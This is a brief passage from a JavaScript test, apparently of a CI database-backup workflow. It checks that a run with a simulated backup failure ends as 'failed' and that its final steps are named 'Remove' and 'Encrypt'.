  const failed = dispatch(DATABASE_WORKFLOW, { inputs: { operation: "backup" }, secrets: SECRETS, until: "never", fake: { FAKE_BACKUP: "1" } });
  assert.equal(failed.result, "failed");
  assert.deepEqual(failed.ran.slice(-2).map(s => s.split(" ")[0]), ["Remove", "Encrypt"]);
});
